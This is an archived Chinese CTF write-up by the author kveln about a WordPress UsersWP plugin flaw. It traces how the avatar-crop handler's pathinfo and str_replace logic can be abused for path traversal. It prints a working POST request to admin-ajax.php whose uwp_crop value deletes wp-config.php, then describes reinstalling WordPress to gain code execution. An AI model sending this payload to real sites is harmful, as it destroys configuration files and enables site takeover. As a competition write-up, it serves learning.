---
title: 强国杯决赛Writeup→
author: kveln
blog_name: guokeya.github.io
blog_url: https://guokeya.github.io/
source_url: https://guokeya.github.io/post/m4_xEqrL4
published_at: '2023-04-14'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- 洞
- CTF
summary: 网鼎杯半决赛渗透wordpress plugin rce分析
license: 版权归原作者所有
content_hash: sha256:b6edb81c15f9c5c795691190b7a57acd58cbe56e1d597698a1ffee2002c0449f
---

> **原文标题**：强国杯决赛Writeup→
> **作者 / 博客**：kveln（[guokeya.github.io](https://guokeya.github.io/)）
> **原文链接**：<https://guokeya.github.io/post/m4_xEqrL4>
> **发布日期**：2023-04-14 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

www.zip。题目给了hint

userwp插件洞。。unlink rce

思路就是userwp unlink 删除一个config.php 重装rce

全局搜unlink。就三个点。一个

![image-20230414212204216](https://c.img.dasctf.com/images/2023414/1681478515770-63877b9e-b8c7-4e08-b366-13f9eda24ad6.png)

这里参数是定死的。没办法。

![image-20230414212302777](https://c.img.dasctf.com/images/2023414/1681478567512-92091076-034b-46e0-8a7e-35a662ec0288.png)

接下来两个都是漏洞点。

直接反推过去。

![image-20230414212421931](https://c.img.dasctf.com/images/2023414/1681478649752-8ecd896b-07f3-4f28-b162-d8bae5199b64.png)

红框中的是一个sign校验。可以构造。先不管，下面POST的uwp_crop直接传参给`$image_url`

![image-20230414212444085](https://c.img.dasctf.com/images/2023414/1681478668471-677e78e6-e0d7-4282-b06e-7375896cfac8.png)

下面就用pathinfo对`$image_url`获取ext和name。传入1.php就会变成1_uwp_avatar_thumb.php

![image-20230414212542418](https://c.img.dasctf.com/images/2023414/1681478727071-d52e93af-44f3-4a0a-acf7-cdd8ce49f808.png)

​ 然后传入uwp_resizeThumbnailImage。函数内容就是返回第一个参数。。不用多看

![image-20230414212745364](https://c.img.dasctf.com/images/2023414/1681478852283-9cd7e0e2-9363-4879-9614-976d65e3f493.png)

所以上面传入1.php会变成1_uwp_avatar_thumb.php。怎么删除config.php呢。

注意这里str_replace。会把`$upload_url`替换为空。

![image-20230414212831318](https://c.img.dasctf.com/images/2023414/1681478895683-0209bc64-abf2-47b5-88f4-a44e355e7fb3.png)

是把`http://host/`替换为空

![image-20230414212935548](https://c.img.dasctf.com/images/2023414/1681478959846-597c33dd-10ef-407e-9f36-77143fc7a82b.png)

![image-20230414214420396](https://c.img.dasctf.com/images/2023414/1681479844692-c73293d9-90c2-4396-b62d-39b068c2fc1d.png)

![image-20230414214431799](https://c.img.dasctf.com/images/2023414/1681479856254-813672fd-00be-4b97-b99c-a0bace974807.png)

```
/../../../../../config.http://127.0.0.1/wp-content/uploadsphp
经过pathinfo时。解析为
array(3) {
  ["dirname"]=>
  string(50) "/../../../../../config.http://127.0.0.1/wp-content"
  ["basename"]=>
  string(10) "uploadsphp"
  ["filename"]=>
  string(10) "uploadsphp"
}
没有Ext了。也就变成了把
uploadsphp. 替换成1_uwp_avatar_thumb.php
由于http://127.0.0.1/wp-content/uploads。这个之后会被替换为空的内容存在。所以没被替换。

然后到了
$cropped = str_replace( $upload_url, '', $cropped );
替换掉了http://127.0.0.1/wp-content/uploads。url又变成了../../../../../config.php
```

最终忽略掉wp_verify_nonce的exp。wp_verify_nonce是队友调的。懒得写了

```
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: 127.0.0.1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:47.0) Gecko/20100101 Firefox/47.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate
Cookie: wordpress_test_cookie=WP+Cookie+check; wordpress_logged_in_5c016e8f0f95f039102cbe8366c5c7f3=test%7C1681652395%7CqtCZU9g4soL133lLkf1pnUbt6zBWpoOCSKthvD3N9ML%7C3a29c08073c831573e877b8dee2e70020332c26d0b91d2f5f319eac5180fd6bc
Connection: close
Cache-Control: max-age=0
Content-Type: application/x-www-form-urlencoded
Content-Length: 112

action=uwp_ajax_login_form&uwp_avatar_crop=1&uwp_crop=/../../../wp-config.http://127.0.0.1/wp-content/uploadsphp
```

最后`http://127.0.0.1/wp-admin/setup-config.php?step=1&language=zh_CN`

重装数据库。登录后台应该就能RCE了。比赛的时候。最后十分钟调出来了。题目不出网bootstrap转半天。。还没拿到nonce就结束了。

下一篇：
[强国杯决赛Writeup→](https://guokeya.github.io/post/JSF9GgDPM/)

Copyright ©
[Powered by Gridea](https://github.com/getgridea/gridea)

[▲](#)
